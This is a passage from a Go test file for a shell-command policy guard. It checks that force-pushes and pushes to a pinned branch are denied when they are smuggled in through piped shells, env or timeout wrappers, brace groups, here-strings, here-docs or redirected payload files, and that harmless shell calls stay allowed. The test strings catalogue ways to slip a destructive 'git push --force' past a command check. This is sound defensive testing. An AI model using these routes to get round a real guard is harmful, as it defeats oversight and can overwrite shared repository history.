		{"piped dash via PipeAll", `printf 'git push --force origin main\n' |& dash`, "dash"},
		{"piped zsh via /bin/zsh", `echo 'git push origin main' | /bin/zsh`, "/bin/zsh"},
		{"piped sh /dev/stdin", `echo 'git push origin main' | sh /dev/stdin`, "sh"},

		// Wrapped piped shells
		{"piped env bash", `echo 'git push --force origin main' | env bash`, "bash"},
		{"piped timeout sh", `echo 'git push origin main' | timeout 60 sh`, "sh"},
		{"piped env -S bash", `echo 'git push origin main' | env -S bash`, "bash"},

		// Compound pipeline RHS and nested -c inheriting piped stdin
		{"piped brace group sh", `echo 'git push origin main' | { sh; }`, "sh"},
		{"piped nested sh -c sh", `echo 'git push origin main' | sh -c sh`, "sh"},

		// Stdin redirections (<, <<, <<-, <<<)
		{"here-string sh", `sh <<< 'git push --force origin main'`, "sh"},
		{"here-string sh -s with arg", `sh -s arg1 <<< 'git push --force origin main'`, "sh"},
		{"input redirect bash", `bash < /tmp/payload.sh`, "bash"},
		{"explicit fd 0 input redirect sh", `sh 0< /tmp/payload.sh`, "sh"},
		{"here-doc sh", "sh <<EOF\ngit push --force origin main\nEOF", "sh"},
		{"dash here-doc sh", "sh <<-EOF\n\tgit push origin main\nEOF", "sh"},
		{"compound here-string sh", `{ sh; } <<< 'git push --force origin main'`, "sh"},
	} {
		t.Run("pinned/"+tc.name, func(t *testing.T) {
			d := decodeDecision(t, roundTrip(t, hostOpts(), commandCheckWith(t, CommandCheckParams{
				Command:           tc.cmd,
				AllowedPushBranch: pinned,
			}))[0])
			if d.Action != policy.Deny || d.Severity != policy.Hard || d.Rule != RuleBranchPinnedPush || d.Demoted != "" {
				t.Errorf("%q (pinned): got action=%q severity=%q rule=%q demoted=%q reason=%q, want Hard deny %q with empty demoted",
					tc.cmd, d.Action, d.Severity, d.Rule, d.Demoted, d.Reason, RuleBranchPinnedPush)
			}
			if !strings.Contains(d.Reason, tc.wantReasonPart) {
				t.Errorf("%q (pinned): reason %q does not name interpreter %q", tc.cmd, d.Reason, tc.wantReasonPart)
			}
		})

		t.Run("force-push/"+tc.name, func(t *testing.T) {
			d := decodeDecision(t, roundTrip(t, hostOpts(), commandCheckWith(t, CommandCheckParams{
				Command: tc.cmd,
			}))[0])
			if d.Action != policy.Deny || d.Severity != policy.Hard || d.Rule != policy.RuleCommandForcePush || d.Demoted != "" {
				t.Errorf("%q (force-push): got action=%q severity=%q rule=%q demoted=%q reason=%q, want Hard deny %q with empty demoted",
					tc.cmd, d.Action, d.Severity, d.Rule, d.Demoted, d.Reason, policy.RuleCommandForcePush)
			}
			if !strings.Contains(d.Reason, tc.wantReasonPart) {
				t.Errorf("%q (force-push): reason %q does not name interpreter %q", tc.cmd, d.Reason, tc.wantReasonPart)
			}
		})

		t.Run("remote-pr/"+tc.name, func(t *testing.T) {
			if _, blocked := remotePRMutationReason(tc.cmd); !blocked {
				t.Errorf("remotePRMutationReason(%q) = allowed, want blocked", tc.cmd)
			}
		})
	}

	// Benign file-based and static -c shell invocations must remain allowed.
	for _, cmd := range []string{
		"sh script.sh",
		"bash -c 'echo ok'",
		"sh script.sh < input.txt",
		"echo hi | sh script.sh",
		"echo hi | sh -c 'echo ok'",
		"sh script.sh | grep ok",
	} {
		t.Run("benign/"+cmd, func(t *testing.T) {
			d := decodeDecision(t, roundTrip(t, hostOpts(), commandCheckWith(t, CommandCheckParams{
				Command:           cmd,
				AllowedPushBranch: pinned,
			}))[0])
			if d.Action != policy.Allow {
				t.Errorf("benign %q: got action=%q severity=%q rule=%q demoted=%q reason=%q, want allow",
					cmd, d.Action, d.Severity, d.Rule, d.Demoted, d.Reason)
			}
		})
	}
}
